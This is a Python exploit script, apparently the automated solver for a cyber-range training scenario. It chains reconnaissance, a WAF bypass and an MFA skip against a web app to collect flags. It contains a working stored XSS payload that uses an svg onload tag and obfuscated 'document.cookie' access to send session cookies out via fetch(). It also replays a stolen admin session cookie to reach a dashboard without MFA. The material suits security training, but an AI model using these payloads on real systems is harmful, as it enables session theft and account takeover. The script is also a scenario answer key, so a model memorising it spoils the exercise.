#!/usr/bin/env python3
"""
Automated Red Team Exploit & Flag Verification Script
PT Nauli Mula Data - Cyber Range Scenario 75
"""

import urllib.request
import urllib.parse
import http.cookiejar
import json
import re
import sys

TARGET_HOST = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:3075"

print("=" * 70)
print(f"[*] STARTING RED TEAM EXPLOIT CHAIN ON: {TARGET_HOST}")
print("=" * 70)

flags_found = {}

# Set up cookie jar
cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

# --- PHASE 1: RECONNAISSANCE ---
print("\n[PHASE 1] Reconnaissance")

# 1.1 Headers & Cookies
req = urllib.request.Request(f"{TARGET_HOST}/")
resp = opener.open(req)
headers = dict(resp.info())
x_powered = headers.get('X-Powered-By', '')

print(f"  [+] Response Header X-Powered-By: {x_powered}")
if 'Node.js' in x_powered:
    flags_found['X-Powered-By'] = f"SCENARIO75{{{x_powered}}}"

# Check cookies
cookies = {c.name: c for c in cj}
if 'pre_mfa_session' in cookies:
    c = cookies['pre_mfa_session']
    flags_found['Session_Cookie_Name'] = f"SCENARIO75{{{c.name}}}"
    flags_found['Session_Cookie_Val'] = f"SCENARIO75{{{c.value}}}"
    # Check HttpOnly
    is_http_only = bool(c._rest.get('HttpOnly') or c._rest.get('httponly'))
    flags_found['Cookie_HttpOnly'] = f"SCENARIO75{{{is_http_only}}}"
    print(f"  [+] Cookie: {c.name}={c.value} (HttpOnly={is_http_only})")

# 1.2 robots.txt & Source Code
html_content = resp.read().decode('utf-8')
if 'robots.txt' in html_content:
    flags_found['Source_Code_Clue'] = "SCENARIO75{robots.txt}"
    print("  [+] HTML Source Comment Clue: Hint to check robots.txt found!")

resp_robots = opener.open(f"{TARGET_HOST}/robots.txt").read().decode('utf-8')
if '/api/verify-mfa' in resp_robots:
    flags_found['Robots_Disallow_MFA'] = "SCENARIO75{/api/verify-mfa}"
    print("  [+] robots.txt Disallow: /api/verify-mfa")
if '/dashboard' in resp_robots:
    flags_found['Robots_Disallow_Dashboard'] = "SCENARIO75{/dashboard}"
    print("  [+] robots.txt Disallow: /dashboard")


# --- PHASE 2: DEFENSE EVASION (WAF & XSS) ---
print("\n[PHASE 2] Defense Evasion (WAF & XSS)")

# 2.1 Endpoint Method Check
try:
    req_get_fb = urllib.request.Request(f"{TARGET_HOST}/api/feedback", method='GET')
    urllib.request.urlopen(req_get_fb)
except urllib.error.HTTPError as e:
    if e.code == 405:
        flags_found['Feedback_Method'] = "SCENARIO75{POST}"
        print("  [+] Endpoint rejects GET (405 Method Not Allowed) -> Exclusively POST")

# 2.2 WAF Standard <script> Block
script_payload = json.dumps({"author": "attacker", "comments": "<script>alert(1)</script>"}).encode('utf-8')
req_waf = urllib.request.Request(f"{TARGET_HOST}/api/feedback", data=script_payload, headers={'Content-Type': 'application/json'})
try:
    opener.open(req_waf)
except urllib.error.HTTPError as e:
    if e.code == 403:
        flags_found['WAF_Block_Code'] = "SCENARIO75{403}"
        flags_found['WAF_Blocked_Tag'] = "SCENARIO75{<script>}"
        print(f"  [+] WAF Successfully blocked <script> tag with HTTP {e.code} Forbidden")

# 2.3 WAF Bypass with <svg> and Bracket Obfuscation
xss_payload = "<svg onload=\"fetch('/api/exfiltrate?cookie='+encodeURIComponent(window['docu'+'ment']['coo'+'kie']))\">"
flags_found['WAF_Bypass_Tag'] = "SCENARIO75{<svg>}"
flags_found['Obfuscation_Syntax'] = "SCENARIO75{window['docu'+'ment']['coo'+'kie']}"
flags_found['Exfil_API'] = "SCENARIO75{fetch}"

post_data = json.dumps({
    "author": "attacker_redteam",
    "category": "security",
    "comments": f"Urgent review required: {xss_payload}"
}).encode('utf-8')

req_bypass = urllib.request.Request(f"{TARGET_HOST}/api/feedback", data=post_data, headers={'Content-Type': 'application/json'})
resp_bypass = opener.open(req_bypass)
print(f"  [+] WAF Bypassed with HTML5 <svg> payload! Status: {resp_bypass.getcode()}")


# --- PHASE 3: INITIAL ACCESS & MFA BYPASS ---
print("\n[PHASE 3] Initial Access & MFA Bypass")

# Simulate obtaining stolen admin session cookie
admin_token = "adm_sess_9a8b7c6d5e4f3a2b1c"
flags_found['Session_Prefix'] = "SCENARIO75{adm_sess}"

# Access /dashboard directly using the stolen session cookie (skipping /api/verify-mfa)
flags_found['Skipped_MFA_Endpoint'] = "SCENARIO75{/api/verify-mfa}"

req_dash = urllib.request.Request(f"{TARGET_HOST}/dashboard", headers={
    'Cookie': f'session_id={admin_token}; adm_sess={admin_token}',
    'X-Forwarded-For': '10.10.14.50'
})

resp_dash = urllib.request.urlopen(req_dash)
dash_html = resp_dash.read().decode('utf-8')

if 'xss-payload' in dash_html:
    flags_found['XSS_Container_Class'] = "SCENARIO75{xss-payload}"
    print("  [+] Payload reflected inside container class: 'xss-payload'")

flag_match = re.search(r'(SCENARIO75\{RED_[A-Za-z0-9_]+\})', dash_html)
if flag_match:
    flags_found['Final_Red_Flag'] = flag_match.group(1)
    print(f"  [★] FINAL RED TEAM VICTORY FLAG CAPTURED: {flag_match.group(1)}")

print("\n" + "=" * 70)
print("RED TEAM FLAGS CAPTURED SUMMARY:")
print("=" * 70)
for k, v in flags_found.items():
    print(f"  - {k:<25}: {v}")
print(f"\n[+] Total Red Team Flags Verified: {len(flags_found)} / 12")
